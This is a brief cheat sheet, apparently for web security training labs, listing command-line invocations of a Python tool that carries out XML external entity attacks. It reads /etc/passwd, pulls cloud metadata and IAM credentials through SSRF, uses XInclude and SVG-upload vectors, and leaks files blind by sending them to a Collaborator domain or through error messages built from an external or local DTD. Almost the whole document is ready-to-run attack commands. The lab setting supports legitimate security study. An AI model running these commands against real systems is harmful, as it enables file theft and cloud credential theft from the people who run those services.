# XXE

Run `probe`, read the response, and follow the tree.

```
python -m lib.xxe.probe <lab-url> --path /product/stock --file file:///etc/hostname --body '<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>' --tag productId
```

## non-blind — the response echoes the file

Point directly at the target file and read it straight from the response.

```
# external entity
python -m lib.xxe.retrieve <lab-url> --path /product/stock --file file:///etc/passwd --body '<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>' --tag productId --vector entity

# SSRF — same as entity, extend --file by hand (…/latest/meta-data/iam/security-credentials/admin)
python -m lib.xxe.retrieve <lab-url> --path /product/stock --file http://169.254.169.254/ --body '<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>' --tag productId --vector entity

# XInclude (no DOCTYPE; --body is a form body, --tag is the form field)
python -m lib.xxe.retrieve <lab-url> --path /product/stock --file file:///etc/passwd --body 'productId=1&storeId=1' --tag productId --vector xinclude

# external entity inside an uploaded SVG avatar
python -m lib.xxe.upload <lab-url> --path '/post?postId=1' --file file:///etc/hostname
```

## blind — the response does not echo the file

Copy a Collaborator payload, then point the entity at it and "Poll now".

```
python -m lib.xxe.probe <lab-url> --path /product/stock --file http://<collaborator-domain>/ --body '<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>' --tag productId
```

### outbound allowed (a DNS/HTTP hit)

Point an external entity at a DTD on your server and exfiltrate through it.

```
# out-of-band: data to Collaborator
python -m lib.xxe.oob <lab-url> <exploit-url> <collaborator-domain> --path /product/stock --file file:///etc/hostname --body '<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>'

# external DTD: data in the error message
python -m lib.xxe.error <lab-url> <exploit-url> --path /product/stock --file file:///etc/passwd --body '<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>'
```

### outbound blocked (no hit)

Load an on-disk DTD and override one of its entities to leak the file in the error message.

```
python -m lib.xxe.error <lab-url> --path /product/stock --file file:///etc/passwd --body '<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>' --local-dtd /usr/share/yelp/dtd/docbookx.dtd --entity ISOamso
```
